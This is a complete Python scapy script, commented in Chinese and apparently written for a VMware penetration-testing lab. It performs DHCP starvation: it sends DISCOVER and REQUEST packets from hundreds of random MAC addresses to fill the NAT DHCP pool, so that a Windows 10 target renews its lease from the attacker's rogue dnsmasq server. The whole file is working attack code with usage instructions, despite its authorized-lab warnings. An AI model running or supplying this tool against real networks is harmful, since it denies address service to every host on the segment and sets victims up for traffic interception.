#!/usr/bin/env python3
"""
DHCP 池耗尽（授权实验用）。

用途：VMware NAT 的 DHCP（192.168.80.2）会和我们伪造的 dnsmasq 抢答。
本脚本用大量随机 MAC 完成 DORA，把 VMware NAT 的地址池占满，
这样目标 Win10 执行 release/renew 时只能拿到 Kali 的 OFFER。

注意：
- 会暂时影响该二层网段上所有依赖 VMware DHCP 新分配地址的虚拟机。
- 只应在自己的隔离实验网段使用。
- 运行需要 root（原始套接字）。
"""
import argparse
import os
import random
import socket
import sys
import time

try:
    from scapy.all import (
        BOOTP,
        DHCP,
        Ether,
        IP,
        UDP,
        AsyncSniffer,
        conf,
        mac2str,
        sendp,
    )
except ImportError:
    print("缺少 scapy，请先安装: sudo apt install python3-scapy", file=sys.stderr)
    sys.exit(1)

conf.checkIPaddr = False
conf.verb = 0

MSG_NAMES = {
    1: "discover",
    2: "offer",
    3: "request",
    4: "decline",
    5: "ack",
    6: "nak",
    7: "release",
    8: "inform",
}


def rand_mac() -> str:
    # 本地管理地址位，避免与真实厂商 OUI 冲突
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(random.randrange(256) for _ in range(5))


def opt(pkt, name):
    if DHCP not in pkt:
        return None
    for item in pkt[DHCP].options:
        if isinstance(item, tuple) and item[0] == name:
            return item[1]
    return None


def msg_type(pkt):
    value = opt(pkt, "message-type")
    if isinstance(value, int):
        return MSG_NAMES.get(value, str(value))
    return value


def norm_ip(value):
    if isinstance(value, bytes):
        try:
            return socket.inet_ntoa(value)
        except OSError:
            return None
    return value


def build_discover(mac: str, xid: int):
    return (
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src="0.0.0.0", dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)
        / DHCP(options=[("message-type", "discover"), "end"])
    )


def build_request(mac: str, xid: int, ip: str, server_id: str):
    options = [("message-type", "request"), ("requested_addr", ip)]
    if server_id:
        options.append(("server_id", server_id))
    options.append("end")
    return (
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src="0.0.0.0", dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(chaddr=mac2str(mac), xid=xid, flags=0x8000)
        / DHCP(options=options)
    )


def main():
    parser = argparse.ArgumentParser(description="DHCP 池耗尽 (实验用)")
    parser.add_argument("--iface", default="eth0")
    parser.add_argument("--count", type=int, default=220, help="每轮随机客户端数量")
    parser.add_argument("--rounds", type=int, default=2)
    parser.add_argument("--wait", type=float, default=5.0, help="每轮等待 DHCP 应答秒数")
    parser.add_argument("--server", default="", help="只完成来自该 server_id 的 OFFER（可选）")
    args = parser.parse_args()

    if os.geteuid() != 0:
        print("需要 root 运行: sudo python3 dhcp_starve.py", file=sys.stderr)
        sys.exit(1)

    print("[!] 注意：本脚本会占满该网段 DHCP 地址池，仅限授权隔离实验环境。")
    print(f"[+] 接口={args.iface} 每轮={args.count} 轮数={args.rounds}")
    if args.server:
        print(f"[+] 只接受 server_id={args.server} 的 OFFER")

    grand_acks = 0
    for round_no in range(1, args.rounds + 1):
        clients = [(rand_mac(), random.randrange(1, 0xFFFFFFFF)) for _ in range(args.count)]
        xids = {xid for _, xid in clients}
        offers = {}
        acks = set()

        def handle_offer(pkt):
            if BOOTP not in pkt or DHCP not in pkt:
                return
            if msg_type(pkt) != "offer":
                return
            xid = pkt[BOOTP].xid
            if xid not in xids:
                return
            server_id = norm_ip(opt(pkt, "server_id"))
            if args.server and server_id != args.server:
                return
            offers[xid] = {
                "ip": norm_ip(pkt[BOOTP].yiaddr),
                "server_id": server_id,
            }

        def handle_ack(pkt):
            if BOOTP not in pkt or DHCP not in pkt:
                return
            if msg_type(pkt) != "ack":
                return
            if pkt[BOOTP].xid in xids:
                acks.add(pkt[BOOTP].xid)

        offer_sniffer = AsyncSniffer(
            iface=args.iface,
            filter="udp and (port 67 or port 68)",
            prn=handle_offer,
            store=False,
        )
        offer_sniffer.start()
        time.sleep(0.2)
        try:
            sendp(
                [build_discover(mac, xid) for mac, xid in clients],
                iface=args.iface,
                inter=0.02,
                verbose=False,
            )
        except OSError as exc:
            print(f"[!] 发送 DISCOVER 失败: {exc}", file=sys.stderr)
        time.sleep(args.wait)
        try:
            offer_sniffer.stop()
        except Exception:
            pass

        print(f"[*] 第 {round_no} 轮: 收到 OFFER {len(offers)} 个，发送 REQUEST ...")

        ack_sniffer = AsyncSniffer(
            iface=args.iface,
            filter="udp and (port 67 or port 68)",
            prn=handle_ack,
            store=False,
        )
        ack_sniffer.start()
        time.sleep(0.2)
        requests = []
        for mac, xid in clients:
            info = offers.get(xid)
            if info and info.get("ip"):
                requests.append(
                    build_request(mac, xid, info["ip"], info.get("server_id"))
                )
        try:
            sendp(requests, iface=args.iface, inter=0.02, verbose=False)
        except OSError:
            pass
        time.sleep(min(args.wait, 2.0))
        try:
            ack_sniffer.stop()
        except Exception:
            pass

        grand_acks += len(acks)
        print(f"[+] 第 {round_no} 轮: ACK {len(acks)} 个 (累计 {grand_acks})")

    print("[+] 完成。现在到 Win10 上执行: ipconfig /release && ipconfig /renew")
    print("    VMware NAT 池中的租约会在其租期到期后自动回收；重启 VMware DHCP 服务可立即恢复。")


if __name__ == "__main__":
    main()
